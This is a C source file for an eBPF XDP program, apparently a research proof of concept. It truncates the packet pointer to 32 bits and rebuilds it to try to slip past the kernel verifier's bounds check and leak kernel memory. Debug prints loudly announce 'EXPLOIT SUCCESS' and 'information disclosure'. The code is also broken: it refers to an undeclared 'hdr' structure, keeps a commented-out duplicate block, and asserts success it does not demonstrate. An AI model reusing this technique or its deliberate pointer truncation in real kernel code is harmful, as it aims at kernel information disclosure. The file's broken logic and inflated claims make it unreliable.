// SPDX-License-Identifier: GPL-2.0
#include "vmlinux.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_endian.h>

char LICENSE[] SEC("license") = "GPL";

/* Packet processing optimization that introduces vulnerability */
#define PACKET_HEADER_SIZE 14

SEC("xdp")
int intptrconv_demo(struct xdp_md *ctx)
{
    void *data     = (void *)(long)ctx->data;
    void *data_end = (void *)(long)ctx->data_end;

    __u32 data_base_truncated;
    void *calculated_ptr;

    // ========================================================================
    // RESEARCH STEP 1: DEMONSTRATE RULE 5.10 VIOLATION
    // ========================================================================
    data_base_truncated = (__u32)(unsigned long)data; // diagnostic required - potential truncation!

    bpf_printk("RESEARCH: Truncated data ptr %p to 0x%x", data, data_base_truncated);
    bpf_printk("RESEARCH: Lost %lu bytes of address information, %p %p",
               (unsigned long)data - (unsigned long)data_base_truncated, (unsigned long)data, (unsigned long)data_base_truncated);

/*    __u32 payload_offset = PACKET_HEADER_SIZE;
    payload_offset += 20; // IPv4 header size placeholder
    payload_offset += 20; // TCP header size placeholder
    */

   	__u32 payload_offset = PACKET_HEADER_SIZE; // Ethernet
   	if (hdr->ipv4) {
   		payload_offset += hdr->ipv4->ihl * 4; // IP header
   	} else if (hdr->ipv6) {
   		payload_offset += 40; // IPv6 header
   	}
   	payload_offset += hdr->tcp_len; // TCP header
    

    // ========================================================================
    // RESEARCH STEP 2-4: VERIFIER BYPASS TECHNIQUE DEVELOPMENT
    // ========================================================================
    unsigned long reconstructed_addr = data_base_truncated; // diagnostic required - truncated pointer
    bpf_printk("RESEARCH 3A: Converted truncated value to scalar: 0x%lx", reconstructed_addr);

    reconstructed_addr += payload_offset;
    bpf_printk("RESEARCH 3B: Added offset %u, new addr: 0x%lx", payload_offset, reconstructed_addr);

    calculated_ptr = (void *)reconstructed_addr; // diagnostic required - creates potentially invalid pointer
    bpf_printk("RESEARCH 3C: Reconstructed pointer: %p", calculated_ptr);

    // ========================================================================
    // RESEARCH STEP 5: BOUNDS CHECK BYPASS STRATEGY
    // ========================================================================
    bpf_printk("RESEARCH 5: Analyzing memory layout confusion...");
    bpf_printk("RESEARCH 5: original_data=%p, calculated_ptr=%p, diff=%ld",
               data, calculated_ptr, (long)calculated_ptr - (long)data);

    bpf_printk("DIAGNOSTIC: data_end=%p, packet_size=%ld bytes",
               data_end, (long)data_end - (long)data);
    bpf_printk("DIAGNOSTIC: calculated_ptr=%p, offset_from_data=%ld",
               calculated_ptr, (long)calculated_ptr - (long)data);

    unsigned long data_addr = (unsigned long)data;
    unsigned long calc_addr = (unsigned long)calculated_ptr;
    unsigned long addr_diff = (calc_addr > data_addr) ? (calc_addr - data_addr) : (data_addr - calc_addr);

    if (addr_diff > 0x1000000000UL) {
        bpf_printk("DIAGNOSTIC: MEMORY REGIONS COMPLETELY DIFFERENT! diff=0x%lx", addr_diff);
    } else if (addr_diff > (unsigned long)(data_end - data)) {
        bpf_printk("DIAGNOSTIC: Outside packet bounds but same memory region, diff=0x%lx", addr_diff);
    } else {
        bpf_printk("DIAGNOSTIC: Within reasonable range of original packet");
    }

    // ========================================================================
    // RESEARCH STEP 6: THE CRITICAL BOUNDS CHECK BYPASS
    // ========================================================================
    if (calculated_ptr + 4 <= data_end) {
        __u32 *payload_data = (__u32 *)calculated_ptr;

        bpf_printk("EXPLOIT SUCCESS: VERIFIER BYPASS - INFORMATION DISCLOSURE at %p = 0x%x",
                   calculated_ptr, *payload_data);

        bpf_printk("EXPLOIT LEAKED DATA: 0x%x from unauthorized kernel addr %p",
                   *payload_data, calculated_ptr);

        if ((unsigned long)calculated_ptr < (unsigned long)data ||
            (unsigned long)calculated_ptr >= (unsigned long)data_end) {
            bpf_printk("EXPLOIT CRITICAL: Reading OUTSIDE original packet boundaries!");
            bpf_printk("EXPLOIT IMPACT: This is REAL information disclosure from kernel memory!");
        } else {
            bpf_printk("EXPLOIT NOTE: Reading within packet but wrong offset due to truncation");
        }

        if (calculated_ptr + 8 <= data_end) {
            __u32 *additional_data = (__u32 *)(calculated_ptr + 4);
            bpf_printk("EXPLOIT ADDITIONAL LEAK: 0x%x from addr %p",
                       *additional_data, additional_data);
        }
    } else {
        bpf_printk("EXPLOIT BOUNDS EXCEEDED: Truncated ptr %p outside bounds (data_end=%p)",
                   calculated_ptr, data_end);
        bpf_printk("EXPLOIT NOTE: This proves truncation attack worked - ptr too far wrong");

        bpf_printk("DIAGNOSTIC: Bounds check FAILED because:");
        bpf_printk("  - calculated_ptr + 4 = %p", calculated_ptr + 4);
        bpf_printk("  - data_end = %p", data_end);
        bpf_printk("  - Condition: %p <= %p is FALSE", calculated_ptr + 4, data_end);
        bpf_printk("DIAGNOSTIC: This is GOOD for security - verifier caught the wrong pointer!");
    }

    return XDP_PASS;
}
